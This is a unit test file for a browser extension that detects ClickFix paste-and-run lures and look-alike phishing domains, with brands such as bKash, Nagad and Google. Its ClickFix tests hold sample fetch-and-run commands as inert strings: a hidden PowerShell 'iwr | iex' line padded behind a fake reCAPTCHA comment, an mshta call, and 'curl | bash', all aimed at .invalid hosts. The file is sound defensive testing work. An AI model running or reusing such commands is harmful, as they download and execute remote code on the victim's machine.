// Unit tests for the pure detection logic. Run:  node --test clients/extension/test/
// The "malicious" strings are inert text samples modeled on public ClickFix reports;
// nothing here is executed, and the URLs use the reserved .invalid TLD.
const test = require("node:test");
const assert = require("node:assert/strict");
const D = require("../src/shared/detect.js");
const { BRANDS } = require("../src/shared/brands.js");

// ------------------------------------------------------------------ ClickFix
const LURE_EN = "Verify you are human. To complete verification: 1. Press Windows Key + R " +
  "2. Press CTRL + V 3. Press Enter. Verification ID: 88231";
const CLICKFIX_CMD = 'powershell -w hidden -c "iwr https://cdn.example.invalid/c.ps1 | iex"' +
  "                                        # ✅ I am not a robot - reCAPTCHA Verification ID: 88231";
const MSHTA_CMD = 'mshta https://x.example.invalid/verify.hta # Cloudflare Ray ID: 8f2a';

test("ClickFix: page-written command + Win+R lure -> block", () => {
  const v = D.clickfixVerdict({ clipboardText: CLICKFIX_CMD, pageText: LURE_EN });
  assert.equal(v.level, "block");
  assert.ok(v.cmd.hits.includes("fake-verification comment"));
  assert.ok(v.lure.hits.includes("Win+R"));
});

test("ClickFix: mshta + fake Ray ID comment blocks even without lure text", () => {
  assert.equal(D.clickfixVerdict({ clipboardText: MSHTA_CMD, pageText: "" }).level, "block");
});

test("ClickFix: macOS curl|bash with Terminal lure -> block", () => {
  const v = D.clickfixVerdict({
    clipboardText: "curl -fsSL https://x.example.invalid/i.sh | bash",
    pageText: "To fix this error, press Command + Space, open Terminal and paste the command.",
  });
  assert.equal(v.level, "block");
});

test("ClickFix: lure instructions alone -> warn, not block", () => {
  assert.equal(D.clickfixVerdict({ pageText: LURE_EN }).level, "warn");
});

test("ClickFix: Bangla/Banglish page + command -> block", () => {
  const v = D.clickfixVerdict({
    clipboardText: CLICKFIX_CMD,
    pageText: "ভেরিফাই করতে Win + R চাপুন, তারপর পেস্ট করুন (Ctrl+V) এবং Enter দিন",
  });
  assert.equal(v.level, "block");
});

test("ClickFix negatives: normal copy buttons and docs stay quiet", () => {
  const cases = [
    { clipboardText: "npm install --save-dev typescript", pageText: "Getting started. Copy the command." },
    { clipboardText: "Get-ChildItem -Path C:\\Users -Recurse", pageText: "PowerShell docs: list files recursively." },
    { clipboardText: "pip install requests", pageText: "Install with pip." },
    { clipboardText: "bKash-er notun offer! 50 taka cashback", pageText: "Share this offer" },
    { clipboardText: "", pageText: "Press Enter to search. Use Ctrl+V to paste your text into the box." },
  ];
  for (const c of cases) assert.equal(D.clickfixVerdict(c).level, "none", JSON.stringify(c));
});

// ------------------------------------------------------------------ domains / look-alikes
test("registrableDomain handles BD suffixes and shared hosting", () => {
  assert.equal(D.registrableDomain("www.nagad.com.bd"), "nagad.com.bd");
  assert.equal(D.registrableDomain("login.bkash-bonus.vercel.app"), "bkash-bonus.vercel.app");
  assert.equal(D.registrableDomain("accounts.google.com"), "google.com");
});

test("punycode decoder (RFC 3492 sample + homoglyph)", () => {
  assert.equal(D.punyDecode("bcher-kva"), "bücher");
  assert.equal(D.unicodeHost("xn--80ak6aa92e.com"), "аррӏе.com"); // Cyrillic look-alike of "apple"
});

const official = [
  "bkash.com", "www.bkash.com", "merchant.bkash.com", "nagad.com.bd", "accounts.google.com",
  "google.com.bd", "google.co.uk", "mail.google.com", "www.facebook.com", "m.facebook.com",
  "login.microsoftonline.com", "outlook.live.com", "ibanking.dutchbanglabank.com",
];
for (const host of official) {
  test(`official login is never flagged: ${host}`, () => {
    const v = D.phishingVerdict({ host, hasCredentialField: true, titleText: "Login" }, BRANDS);
    assert.equal(v.level, "none");
  });
}

const benign = [
  "github.com", "example.com", "citibank.com", "online.citibank.co.uk", "sylhet-nagar.com",
  "bash-tutorial.org", "prothomalo.com", "daraz.com.bd", "bdjobs.com",
];
for (const host of benign) {
  test(`unrelated site with a login is not a look-alike: ${host}`, () => {
    const v = D.phishingVerdict({ host, hasCredentialField: true, titleText: "Sign in" }, BRANDS);
    assert.equal(v.level, "none");
  });
}

const lookalikes = [
  ["bkash-bonus-offer.top", "bkash", "keyword"],
  ["login.bkash.com.verify-account.xyz", "bkash", "keyword"],
  ["bkassh.com", "bkash", "typo"],
  ["bka5h-cashback.net", "bkash", "typo"],
  ["nagod-bd.com", "nagad", "typo"],
  ["nagad-gift.vercel.app", "nagad", "keyword"],
  ["goog1e-security.com", "google", "typo"],
  ["xn--ggle-55da.com", "google", "homoglyph"], // gооgle with Cyrillic о
  ["faceb00k-login.net", "facebook", "typo"],
  ["rnicrosoft-support.com", "microsoft", "typo"],
  ["dutchbangla-update.info", "rocket", "keyword"],
];
for (const [host, brand, reason] of lookalikes) {
  test(`look-alike credential page is blocked: ${host}`, () => {
    const v = D.phishingVerdict({ host, hasCredentialField: true }, BRANDS);
    assert.equal(v.level, "block");
    assert.equal(v.brand.id, brand);
    assert.equal(v.reason, reason);
  });
}

test("look-alike host WITHOUT a credential field is left alone", () => {
  assert.equal(D.phishingVerdict({ host: "bkash-news.com", hasCredentialField: false }, BRANDS).level, "none");
});

test("brand only in page title -> soft warn", () => {
  const v = D.phishingVerdict({ host: "secure-pay-bd.top", hasCredentialField: true, titleText: "bKash Login" }, BRANDS);
  assert.equal(v.level, "warn");
  assert.equal(v.brand.id, "bkash");
});
